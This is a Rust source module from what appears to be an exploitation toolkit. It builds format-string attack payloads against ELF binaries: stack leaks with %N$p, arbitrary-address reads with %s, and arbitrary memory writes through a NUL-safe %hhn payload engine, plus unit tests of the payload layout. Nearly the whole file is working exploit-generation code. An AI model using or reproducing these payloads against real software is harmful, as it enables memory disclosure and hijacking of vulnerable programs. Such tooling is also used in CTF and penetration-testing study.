// ===========================================================================
// FORMAT STRING AUTO-EXPLOIT
// ===========================================================================

use crate::format_string::{self, Architecture as EngineArch};
use std::collections::HashMap;

/// Format string exploit builder
pub struct FormatString {
    pub binary_path: String,
    pub offset: usize,
    pub arch: Architecture,
    pub writes: HashMap<u64, u64>, // address -> value
}

#[derive(Debug, Clone)]
pub enum Architecture {
    X8664,
    I386,
}

impl Architecture {
    /// Pointer width in bytes for this architecture.
    fn pointer_size(&self) -> usize {
        match self {
            Architecture::X8664 => 8,
            Architecture::I386 => 4,
        }
    }

    /// Map to the canonical payload engine architecture.
    fn engine(&self) -> EngineArch {
        match self {
            Architecture::X8664 => EngineArch::X64,
            Architecture::I386 => EngineArch::X86,
        }
    }
}

impl FormatString {
    /// Create a new format string exploiter
    ///
    /// # Example
    /// ```no_run
    /// # use talon::fmtstr_tools::FormatString;
    /// # fn main() -> Result<(), String> {
    /// let mut fmt = FormatString::new("./vuln", 6)?;
    /// fmt.write(0x601048, 0xdeadbeef);
    /// let payload = fmt.generate()?;
    /// # Ok(())
    /// # }
    /// ```
    pub fn new(binary_path: &str, offset: usize) -> Result<Self, String> {
        log::info!("Initializing format string exploit for {}", binary_path);
        log::info!("Format string offset: {}", offset);

        // Detect architecture
        let arch = Self::detect_arch(binary_path)?;

        Ok(FormatString {
            binary_path: binary_path.to_string(),
            offset,
            arch,
            writes: HashMap::new(),
        })
    }

    /// Add a write operation
    pub fn write(&mut self, address: u64, value: u64) {
        log::info!("Queueing write: 0x{:x} = 0x{:x}", address, value);
        self.writes.insert(address, value);
    }

    /// Generate a leak payload for a specific offset
    pub fn leak(&self, target_offset: usize) -> String {
        format!("%{}$p", target_offset)
    }

    /// Generate a leak payload that reads the string at `address` via `%s`.
    ///
    /// The format specifier is emitted first and the pointer is appended at a
    /// word-aligned tail, so a NUL byte inside the address cannot truncate the
    /// payload before the specifier is parsed.
    pub fn leak_address(&self, address: u64) -> Vec<u8> {
        let ptr_size = self.arch.pointer_size();

        // Solve for the number of format-buffer words needed so the argument
        // index of the appended pointer stays correct as the string grows.
        let mut words = 1usize;
        loop {
            let fmt = format!("%{}$s", self.offset + words);
            if words > 64 || fmt.len().div_ceil(ptr_size) <= words {
                let mut payload = fmt.into_bytes();
                payload.resize(words * ptr_size, b'A');
                payload.extend_from_slice(&address.to_le_bytes()[..ptr_size]);
                return payload;
            }
            words += 1;
        }
    }

    /// Generate full exploit payload for all queued writes.
    ///
    /// Delegates to the canonical payload engine, which places the format
    /// specifiers before the address table (NUL-safe) and solves argument
    /// indices against the final word count.
    pub fn generate(&self) -> Result<Vec<u8>, String> {
        if self.writes.is_empty() {
            return Err("No writes specified".to_string());
        }

        log::info!(
            "Generating optimized format string payload for {} writes",
            self.writes.len()
        );

        // Sort by address for deterministic output across HashMap orderings.
        let mut writes: Vec<(u64, u64)> = self.writes.iter().map(|(a, v)| (*a, *v)).collect();
        writes.sort_by_key(|(addr, _)| *addr);

        let payload =
            format_string::create_format_string_payload(self.offset, writes, self.arch.engine())?;
        log::info!("Generated payload: {} bytes", payload.len());
        Ok(payload)
    }

    /// Generate a payload that writes `value` at `address`.
    pub fn generate_write_payload(&self, address: u64, value: u64) -> Vec<u8> {
        format_string::create_format_string_payload(
            self.offset,
            vec![(address, value)],
            self.arch.engine(),
        )
        .unwrap_or_default()
    }

    /// Detect architecture
    fn detect_arch(binary_path: &str) -> Result<Architecture, String> {
        use goblin::Object;
        use std::fs;

        let buffer = fs::read(binary_path).map_err(|e| format!("Failed to read binary: {}", e))?;

        match Object::parse(&buffer) {
            Ok(Object::Elf(elf)) => match elf.header.e_machine {
                goblin::elf::header::EM_X86_64 => Ok(Architecture::X8664),
                goblin::elf::header::EM_386 => Ok(Architecture::I386),
                _ => Err("Unsupported architecture".to_string()),
            },
            _ => Err("Not an ELF binary".to_string()),
        }
    }
}

// ----------------------------------------------------------------------------
// HELPER FUNCTIONS
// ----------------------------------------------------------------------------

/// Quick format string leak payload
pub fn fmtstr_leak(offset: usize) -> String {
    format!("%{}$p", offset)
}

/// Quick format string write of `value` at `address` (64-bit targets).
///
/// Produces a NUL-safe byte-wise payload via the canonical engine, so the
/// specifiers precede the address table and every byte of the value lands.
pub fn fmtstr_write(address: u64, value: u64, offset: usize) -> Vec<u8> {
    format_string::create_format_string_payload(offset, vec![(address, value)], EngineArch::X64)
        .unwrap_or_default()
}

/// Generate payload to leak stack values
pub fn fmtstr_leak_stack(start_offset: usize, count: usize) -> String {
    let mut payload = String::new();
    for i in 0..count {
        payload.push_str(&format!("%{}$p.", start_offset + i));
    }
    payload
}

/// Find format string offset automatically
pub fn find_fmtstr_offset(binary_path: &str) -> Result<usize, String> {
    log::info!(
        "Attempting to find format string offset for {}",
        binary_path
    );

    // In a real implementation, this would:
    // 1. Run the binary with test patterns
    // 2. Analyze output to find where input appears
    // 3. Calculate offset

    log::warn!("Auto-offset detection requires process execution");
    Err("Manual mode: Test with 'AAAA.%p.%p.%p...' to find offset".to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_fmtstr_leak() {
        let payload = fmtstr_leak(6);
        assert_eq!(payload, "%6$p");
    }

    #[test]
    fn test_fmtstr_leak_stack() {
        let payload = fmtstr_leak_stack(5, 3);
        assert!(payload.contains("%5$p"));
        assert!(payload.contains("%6$p"));
        assert!(payload.contains("%7$p"));
    }

    #[test]
    fn test_format_string_creation() {
        // Would need a real binary to fully test
        assert_eq!(std::mem::size_of::<FormatString>() > 0, true);
    }

    #[test]
    fn test_fmtstr_write_specifiers_precede_first_nul() {
        // 0x601020 contains a NUL in its top bytes; the write specifiers must
        // all appear before the first NUL byte or printf stops parsing early.
        let payload = fmtstr_write(0x601020, 0xdeadbeef, 6);
        let first_nul = payload
            .iter()
            .position(|&b| b == 0)
            .unwrap_or(payload.len());
        let last_hhn = payload
            .windows(3)
            .rposition(|w| w == b"hhn")
            .map(|p| p + 3)
            .unwrap_or(0);
        assert!(last_hhn > 0, "expected at least one write specifier");
        assert!(
            last_hhn <= first_nul,
            "write specifiers must precede the first NUL byte"
        );
    }

    #[test]
    fn test_leak_address_specifier_before_address() {
        let fmt = FormatString {
            binary_path: String::new(),
            offset: 6,
            arch: Architecture::X8664,
            writes: HashMap::new(),
        };
        let payload = fmt.leak_address(0x400000);
        // The %s specifier is emitted before the appended pointer.
        let s_pos = payload.windows(2).position(|w| w == b"$s").unwrap();
        let first_nul = payload
            .iter()
            .position(|&b| b == 0)
            .unwrap_or(payload.len());
        assert!(s_pos < first_nul);
    }
}
